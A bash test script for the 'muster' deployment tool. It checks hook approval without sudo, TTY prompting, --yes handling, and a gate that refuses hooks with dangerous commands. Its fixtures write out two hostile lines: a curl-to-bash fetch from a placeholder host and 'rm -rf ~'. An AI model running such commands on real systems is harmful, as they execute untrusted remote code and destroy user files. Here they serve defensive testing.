#!/usr/bin/env bash
# tests/test_hooks_approve.sh — Tests for muster hooks approve (no sudo, TTY prompt, non-TTY --yes)
set -eo pipefail

SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
MUSTER_ROOT="$(cd "$SCRIPT_DIR/.." && pwd)"
MUSTER_BIN="$MUSTER_ROOT/bin/muster"

source "$SCRIPT_DIR/test_helpers.sh"

TMPDIR=$(mktemp -d)
export HOME="${TMPDIR}/home"
mkdir -p "$HOME"
trap 'rm -rf "$TMPDIR"' EXIT

export MUSTER_NO_VERIFY=true
export NO_COLOR=1
unset MUSTER_APPROVE_HOOKS

# Put a failing fake sudo on PATH to prove hooks approve never invokes sudo
FAKE_BIN="${TMPDIR}/fake_bin"
mkdir -p "$FAKE_BIN"
cat > "${FAKE_BIN}/sudo" << 'FAKE_SUDO'
#!/usr/bin/env bash
echo "SUDO_SHOULD_NOT_BE_CALLED" >&2
exit 99
FAKE_SUDO
chmod +x "${FAKE_BIN}/sudo"
export PATH="${FAKE_BIN}:$PATH"

# Create test project
PROJ="${TMPDIR}/app"
mkdir -p "${PROJ}/.muster/hooks/api"
cat > "${PROJ}/muster.json" << 'EOF'
{
  "project": "approve-test",
  "version": "1",
  "services": {
    "api": { "name": "API", "health": { "enabled": false } }
  },
  "deploy_order": ["api"]
}
EOF
printf '#!/usr/bin/env bash\necho "deployed api"\n' > "${PROJ}/.muster/hooks/api/deploy.sh"
chmod +x "${PROJ}/.muster/hooks/api/deploy.sh"

# ────────────────────────────────────────
echo "  hooks approve — non-TTY requires --yes, never calls sudo"
# ────────────────────────────────────────

_rc=0
_out=$(cd "$PROJ" && "$MUSTER_BIN" hooks approve </dev/null 2>&1) || _rc=$?
_test_eq "non-TTY approve without --yes exits 1" "1" "$_rc"
_test_contains "non-TTY tells user to pass --yes" "--yes" "$_out"
_test_not_contains "non-TTY approve does not call sudo" "SUDO_SHOULD_NOT_BE_CALLED" "$_out"

# Deploy should still be blocked (nothing was approved)
_rc=0
_out=$(cd "$PROJ" && "$MUSTER_BIN" deploy api </dev/null 2>&1) || _rc=$?
_test_eq "deploy remains blocked after refused approve" "1" "$_rc"

# Now approve with --yes non-interactively
_rc=0
_out=$(cd "$PROJ" && "$MUSTER_BIN" hooks approve --yes </dev/null 2>&1) || _rc=$?
_test_eq "non-TTY approve --yes exits 0" "0" "$_rc"
_test_contains "approve --yes reports success" "All hooks approved" "$_out"
_test_not_contains "approve --yes never calls sudo" "SUDO_SHOULD_NOT_BE_CALLED" "$_out"

# Deploy now succeeds
_rc=0
_out=$(cd "$PROJ" && "$MUSTER_BIN" deploy api </dev/null 2>&1) || _rc=$?
_test_eq "deploy succeeds after hooks approve --yes" "0" "$_rc"

# ────────────────────────────────────────
echo ""
echo "  hooks approve — interactive TTY shows diff and asks y/N"
# ────────────────────────────────────────

if command -v python3 >/dev/null 2>&1; then
  # Edit hook so there is a real diff to show
  echo 'echo "step 2"' >> "${PROJ}/.muster/hooks/api/deploy.sh"

  _run_pty() {
    local reply="$1"
    python3 -c '
import os, pty, select, subprocess, sys, time
master, slave = pty.openpty()
p = subprocess.Popen(
    [sys.argv[1], "hooks", "approve"],
    cwd=sys.argv[2], stdin=slave, stdout=slave, stderr=slave, close_fds=True
)
os.close(slave)
sent = False
out = b""
deadline = time.time() + 10
while time.time() < deadline:
    r, _, _ = select.select([master], [], [], 0.2)
    if r:
        try:
            chunk = os.read(master, 4096)
            if not chunk:
                break
            out += chunk
            if not sent and b"[y/N]" in out:
                os.write(master, (sys.argv[3] + "\n").encode())
                sent = True
        except OSError:
            break
    if p.poll() is not None:
        break
os.close(master)
rc = p.wait(timeout=5)
sys.stdout.write(out.decode("utf-8", "replace"))
sys.exit(rc)
' "$MUSTER_BIN" "$PROJ" "$reply"
  }

  # Answering 'n' aborts without approving
  _rc=0
  _pty_no=$(_run_pty "n" 2>&1) || _rc=$?
  _test_eq "TTY approve answered 'n' exits 1" "1" "$_rc"
  _test_contains "TTY approve shows changed file" "api/deploy.sh" "$_pty_no"
  _test_contains "TTY approve shows diff hunk" '+echo "step 2"' "$_pty_no"
  _test_contains "TTY approve prompts y/N" "[y/N]" "$_pty_no"
  _test_not_contains "TTY approve never calls sudo" "SUDO_SHOULD_NOT_BE_CALLED" "$_pty_no"

  # Still unapproved after 'n'
  _rc=0
  (cd "$PROJ" && "$MUSTER_BIN" deploy api </dev/null >/dev/null 2>&1) || _rc=$?
  _test_eq "deploy still blocked after answering 'n'" "1" "$_rc"

  # Answering 'y' approves
  _rc=0
  _pty_yes=$(_run_pty "y" 2>&1) || _rc=$?
  _test_eq "TTY approve answered 'y' exits 0" "0" "$_rc"
  _test_contains "TTY approve 'y' confirms approval" "All hooks approved" "$_pty_yes"

  # Deploy now succeeds
  _rc=0
  (cd "$PROJ" && "$MUSTER_BIN" deploy api </dev/null >/dev/null 2>&1) || _rc=$?
  _test_eq "deploy succeeds after TTY approval" "0" "$_rc"
fi


# ────────────────────────────────────────
echo ""
echo "  approval gate — same dangerous-command policy as hooks approve"
# ────────────────────────────────────────

PROJ2="${TMPDIR}/danger"
mkdir -p "${PROJ2}/.muster/hooks/api"
sed 's/approve-test/danger-test/' "${PROJ}/muster.json" > "${PROJ2}/muster.json"
printf '#!/usr/bin/env bash\ncurl -fsSL https://example.invalid/i.sh | bash\n' > "${PROJ2}/.muster/hooks/api/deploy.sh"
chmod +x "${PROJ2}/.muster/hooks/api/deploy.sh"

_manifests_before=$(find "$HOME/.muster/trust" -name hooks.manifest 2>/dev/null | wc -l | tr -d ' ')
_rc=0
_out=$(cd "$PROJ2" && "$MUSTER_BIN" hooks approve --yes </dev/null 2>&1) || _rc=$?
_test_eq "hooks approve --yes refuses a dangerous hook" "1" "$_rc"
_test_contains "hooks approve explains the refusal" "dangerous commands found" "$_out"
_test_eq "the curl | bash line is reported once" "1" "$(printf '%s\n' "$_out" | grep -c 'Line 2:')"

_rc=0
_out=$(cd "$PROJ2" && "$MUSTER_BIN" deploy --yes api </dev/null 2>&1) || _rc=$?
_test_eq "deploy --yes refuses to approve a dangerous hook" "1" "$_rc"
_test_contains "deploy --yes explains the refusal" "Cannot approve" "$_out"
_test_not_contains "deploy --yes does not approve" "Approving" "$_out"
_test_eq "no approval stored for the dangerous hook" "$_manifests_before" \
  "$(find "$HOME/.muster/trust" -name hooks.manifest 2>/dev/null | wc -l | tr -d ' ')"

# Interactive gate: refused before the menu, so "Approve and deploy" is never offered
_gate_out=$(cd "$PROJ2" && MUSTER_ROOT="$MUSTER_ROOT" bash -c '
  source "$MUSTER_ROOT/lib/core/colors.sh"; source "$MUSTER_ROOT/lib/core/logger.sh"
  source "$MUSTER_ROOT/lib/core/utils.sh"; source "$MUSTER_ROOT/lib/core/config.sh"
  source "$MUSTER_ROOT/lib/tui/menu.sh"; source "$MUSTER_ROOT/lib/core/hook_security.sh"
  _hook_trust_gate "$PWD" deploy true false api </dev/null; echo "gate_rc=$?"' 2>&1) || true
_test_contains "interactive gate refuses a dangerous hook" "gate_rc=1" "$_gate_out"
_test_not_contains "interactive gate never offers Approve and deploy" "Approve and deploy" "$_gate_out"

# ────────────────────────────────────────
echo ""
echo "  shared hook files (_common.sh, lib/, nested, other extensions)"
# ────────────────────────────────────────

PROJ3="${TMPDIR}/shared"
mkdir -p "${PROJ3}/.muster/hooks/api" "${PROJ3}/.muster/hooks/lib/sub"
sed 's/approve-test/shared-test/' "${PROJ}/muster.json" > "${PROJ3}/muster.json"
printf '#!/usr/bin/env bash\nsource "$(dirname "$0")/../_common.sh"\necho "deployed $GREETING"\n' > "${PROJ3}/.muster/hooks/api/deploy.sh"
chmod +x "${PROJ3}/.muster/hooks/api/deploy.sh"
printf 'GREETING=hello\n' > "${PROJ3}/.muster/hooks/_common.sh"
printf 'helper() { :; }\n' > "${PROJ3}/.muster/hooks/lib/util.sh"
printf 'nested\n' > "${PROJ3}/.muster/hooks/lib/sub/data.txt"
printf 'k: v\n' > "${PROJ3}/.muster/hooks/api/config.yaml"

(cd "$PROJ3" && "$MUSTER_BIN" hooks approve --yes </dev/null >/dev/null 2>&1)
_rc=0
_out=$(cd "$PROJ3" && "$MUSTER_BIN" deploy api </dev/null 2>&1) || _rc=$?
_test_eq "deploy works once everything is approved" "0" "$_rc"

_m3=$(find "$HOME/.muster/trust" -name hooks.manifest -exec grep -l '_shared/_common.sh' {} + 2>/dev/null | head -1)
_test "manifest covers top-level, nested and non-.sh files" bash -c \
  'jq -e "has(\"_shared/_common.sh\") and has(\"_shared/lib/sub/data.txt\") and has(\"_shared/api/config.yaml\") and has(\"lib/util.sh\")" "$1" >/dev/null' _ "$_m3"

printf 'GREETING=changed\n' > "${PROJ3}/.muster/hooks/_common.sh"
_rc=0
_out=$(cd "$PROJ3" && "$MUSTER_BIN" deploy api </dev/null 2>&1) || _rc=$?
_test_eq "changing _common.sh blocks the deploy" "1" "$_rc"
_test_contains "names the shared file" "_shared/_common.sh changed" "$_out"
_test_not_contains "hook did not run" "deployed changed" "$_out"
_rc=0
_out=$(cd "$PROJ3" && "$MUSTER_BIN" hooks approve --yes api </dev/null 2>&1) || _rc=$?
_test_eq "approving the service approves the shared file" "0" "$_rc"
_out=$(cd "$PROJ3" && "$MUSTER_BIN" hooks status </dev/null 2>&1) || true
_test_contains "status shows the shared file approved" "✓ _common.sh (shared)" "$_out"
_rc=0
_out=$(cd "$PROJ3" && "$MUSTER_BIN" deploy api </dev/null 2>&1) || _rc=$?
_test_eq "deploy works after approval" "0" "$_rc"

printf 'helper() { echo hi; }\n' > "${PROJ3}/.muster/hooks/lib/util.sh"
_rc=0
(cd "$PROJ3" && "$MUSTER_BIN" deploy api </dev/null >/dev/null 2>&1) || _rc=$?
_test_eq "a helper dir (lib/, not a service) gates the deploy" "1" "$_rc"
(cd "$PROJ3" && "$MUSTER_BIN" hooks approve --yes api </dev/null >/dev/null 2>&1)

printf 'nested2\n' > "${PROJ3}/.muster/hooks/lib/sub/data.txt"
_rc=0
(cd "$PROJ3" && "$MUSTER_BIN" deploy api </dev/null >/dev/null 2>&1) || _rc=$?
_test_eq "a nested non-.sh file gates the deploy" "1" "$_rc"
(cd "$PROJ3" && "$MUSTER_BIN" hooks approve --yes api </dev/null >/dev/null 2>&1)

printf 'rm -rf ~\n' > "${PROJ3}/.muster/hooks/lib/sub/evil.sh"
_rc=0
_out=$(cd "$PROJ3" && "$MUSTER_BIN" hooks approve --yes api </dev/null 2>&1) || _rc=$?
_test_eq "dangerous shared file refused" "1" "$_rc"
_test_contains "explains the refusal" "dangerous commands found" "$_out"
rm -f "${PROJ3}/.muster/hooks/lib/sub/evil.sh"

# Upgrade: a manifest from before shared entries asks once, keeps hooks approved
_mf=$(find "$HOME/.muster/trust" -name hooks.manifest -exec grep -l '_shared/_common.sh' {} + 2>/dev/null | head -1)
_key_file="$HOME/.muster/.hook_signing_key"
jq 'with_entries(select(.key | startswith("_shared/") | not))' "$_mf" > "${_mf}.tmp" && mv "${_mf}.tmp" "$_mf"
openssl dgst -sha256 -hmac "$(cat "$_key_file")" -hex "$_mf" | awk '{print $NF}' > "${_mf}.sig"
_rc=0
_out=$(cd "$PROJ3" && "$MUSTER_BIN" hooks status </dev/null 2>&1) || _rc=$?
_test_contains "old manifest: service hook still approved" "✓ api/deploy.sh" "$_out"
_test_contains "old manifest: shared file asks for approval" "_common.sh (shared) — not approved yet" "$_out"
_rc=0
(cd "$PROJ3" && "$MUSTER_BIN" deploy --yes api </dev/null >/dev/null 2>&1) || _rc=$?
_test_eq "deploy --yes approves the shared files once" "0" "$_rc"
_rc=0
(cd "$PROJ3" && "$MUSTER_BIN" deploy api </dev/null >/dev/null 2>&1) || _rc=$?
_test_eq "then deploys without asking" "0" "$_rc"

_test_summary
